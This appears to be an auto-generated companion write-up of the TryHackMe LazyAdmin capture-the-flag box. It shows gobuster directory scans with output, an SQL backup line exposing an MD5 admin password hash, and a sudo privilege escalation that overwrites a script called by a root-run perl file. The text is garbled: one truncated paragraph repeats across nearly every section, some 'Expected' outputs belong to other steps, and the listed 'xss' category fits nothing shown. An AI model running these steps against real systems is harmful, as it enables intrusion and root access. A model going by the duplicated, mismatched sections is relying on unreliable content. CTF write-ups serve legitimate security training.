# Enumeration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7C1E9B322D049816`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/TryHackMe/LazyAdmin/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/LazyAdmin/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** TryHackMe
**Difficulty:** 

## Description

gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 -o gobusterScan.txt let's do a second one for good measure: gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirb/common.txt -t 50 -o gobusterScan2.txt Okay... since /content is really the only useful directory here... let's run a scan on that gobuster dir -u http://{target_ip}/content/ -w /usr/share/wordlists/dirb/common.txt -t 50 -o gobusterScan3.txt /js and /inc also might have some interesting stuff /inc/latest.txt confirms that this is sweetrice version 1.5.1! /inc/ads should be taken note of. It become useful later /inc/mysql_backup/ has a file that looks interesti

## Concept

gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 -o gobusterScan.txt let's do a second one for good measure: gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirb/common.txt -t 50 -o gobusterScan2.txt Okay... since /content is really the only useful directory here... let's run a scan on that gobuster dir -u http://{target_ip}/content/ -w /usr/share/wordlists/dirb/common.txt -t 50 -o gobusterScan3.txt /js and /inc also might have some interesting stuff /inc/latest.txt confirms that this is sweetrice version 1.5.1! /inc/ads should be taken note of. It become useful later /inc/mysql_backup/ has a file that looks interesti

## Objective

Reproduce the documented solution for Enumeration and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Gobuster
- Gobuster (command 2)
- sql database
- privesc

## Tools

nmap, gobuster, dirb, nikto, netcat, file, john

## Phases

### analysis: Gobuster

gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 -o gobusterScan.txt let's do a second one for good measure: gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirb/common.txt -t 50 -o gobusterScan2.txt Okay... since /content is really the only useful directory here... let's run a scan on that gobuster dir -u http://{target_ip}/content/ -w /usr/share/wordlists/dirb/common.txt -t 50 -o gobusterScan3.txt /js and /inc also migh

```bash
/content (Status: 301)
/server-status (Status: 403)
```

**Expected:** ===============================================================
Gobuster v3.0.1
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
===============================================================
[+] Url:            http://{target_ip}/
[+] Threads:        50
[+] Wordlist:       /usr/share/wordlists/dirb/common.txt
[+] Status codes:   200,204,301,302,307,401,403
[+] User Agent:     gobuster/3.0.1
[+] Timeout:        10s
===============================================================
2020/11/14 03:45:44 Starting gobuster
===============================================================
/.htpasswd (Status: 403)
/.htaccess (Status: 403)
/content (Status: 301)
/.hta (Status: 403)
/index.html (Status: 200)
/server-status (Status: 403)
===============================================================
2020/11/14 03:45:59 Finished
===============================================================

### analysis: Gobuster (command 2)

gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 -o gobusterScan.txt let's do a second one for good measure: gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirb/common.txt -t 50 -o gobusterScan2.txt Okay... since /content is really the only useful directory here... let's run a scan on that gobuster dir -u http://{target_ip}/content/ -w /usr/share/wordlists/dirb/common.txt -t 50 -o gobusterScan3.txt /js and /inc also migh

```bash
Gobuster v3.0.1
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
===============================================================
[+] Url:            http://{target_ip}/content/
[+] Threads:        50
[+] Wordlist:       /usr/share/wordlists/dirb/common.txt
[+] Status codes:   200,204,301,302,307,401,403
[+] User Agent:     gobuster/3.0.1
[+] Timeout:        10s
===============================================================
2020/11/14 03:58:00 Starting gobuster
===============================================================
/_themes (Status: 301)
/.htpasswd (Status: 403)
/as (Status: 301)
/attachment (Status: 301)
/.hta (Status: 403)
/.htaccess (Status: 403)
/images (Status: 301)
/inc (Status: 301)
/index.php (Status: 200)
/js (Status: 301)
===============================================================
2020/11/14 03:58:15 Finished
===============================================================
```

**Expected:** ===============================================================
Gobuster v3.0.1
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
===============================================================
[+] Url:            http://{target_ip}/
[+] Threads:        50
[+] Wordlist:       /usr/share/wordlists/dirb/common.txt
[+] Status codes:   200,204,301,302,307,401,403
[+] User Agent:     gobuster/3.0.1
[+] Timeout:        10s
===============================================================
2020/11/14 03:45:44 Starting gobuster
===============================================================
/.htpasswd (Status: 403)
/.htaccess (Status: 403)
/content (Status: 301)
/.hta (Status: 403)
/index.html (Status: 200)
/server-status (Status: 403)
===============================================================
2020/11/14 03:45:59 Finished
===============================================================

### analysis: sql database

there was an sql file stored at /as/inc/my_sql_backup/ looking through it, there's a line with the following content: this doesn't look like the actual password though. It's more likely a hash the hash is in hex and 32 characters long... its probably MD5

```php
14 => 'INSERT INTO `%--%_options` VALUES(\'1\',\'global_setting\',\'a:17:{s:4:\\"name\\";s:25:\\"Lazy Admin&#039;s Website\\";s:6:\\"author\\";s:10:\\"Lazy Admin\\";s:5:\\"title\\";s:0:\\"\\";s:8:\\"keywords\\";s:8:\\"Keywords\\";s:11:\\"description\\";s:11:\\"Description\\";s:5:\\"admin\\";s:7:\\"manager\\";s:6:\\"passwd\\";s:32:\\"42f749ade7f9e195bf475f37a44cafcb\\";s:5:\\"close\\";i:1;s:9:\\"close_tip\\";s:454:\\"Welcome to SweetRice - Thank your for install SweetRice as your website management system.This site is building now , please come late.If you are the webmaster,please go to Dashboard -> General -> Website setting and uncheck the checkbox \\"Site close\\" to open your website.More help at Tip for Basic CMS SweetRice installed\\";s:5:\\"cache\\";i:0;s:13:\\"cache_expired\\";i:0;s:10:\\"user_track\\";i:0;s:11:\\"url_rewrite\\";i:0;s:4:\\"logo\\";s:0:\\"\\";s:5:\\"theme\\";s:0:\\"\\";s:4:\\"lang\\";s:9:\\"en-us.php\\";s:11:\\"admin_email\\";N;}\',\'1575023409\');',
```

### privilege_escalation: privesc

we can assume the root.txt file is in the root directory, but how do we get it? running sudo -l gives us the following output: unfortunately we can't edit that script, but when we cat it out, we can see that itguy made the mistake of running a script inside his sudo script: let's edit the script running with echo "cat /root/root.txt" > /etc/copy.sh now, let's run the original script with sudo perl backup.pl unfortunately, doing that on the machine occasionally got me the following message: that

Documented artifact:
Matching Defaults entries for www-data on THM-Chal:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on THM-Chal:
    (ALL) NOPASSWD: /usr/bin/perl /home/itguy/backup.pl

**Expected:** sudo: no tty present and no askpass program specified

### privilege_escalation: privesc (command 2)

we can assume the root.txt file is in the root directory, but how do we get it? running sudo -l gives us the following output: unfortunately we can't edit that script, but when we cat it out, we can see that itguy made the mistake of running a script inside his sudo script: let's edit the script running with echo "cat /root/root.txt" > /etc/copy.sh now, let's run the original script with sudo perl backup.pl unfortunately, doing that on the machine occasionally got me the following message: that

```perl
#!/usr/bin/perl

system("sh", "/etc/copy.sh");
```

**Expected:** sudo: no tty present and no askpass program specified

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/TryHackMe/LazyAdmin/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/LazyAdmin/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
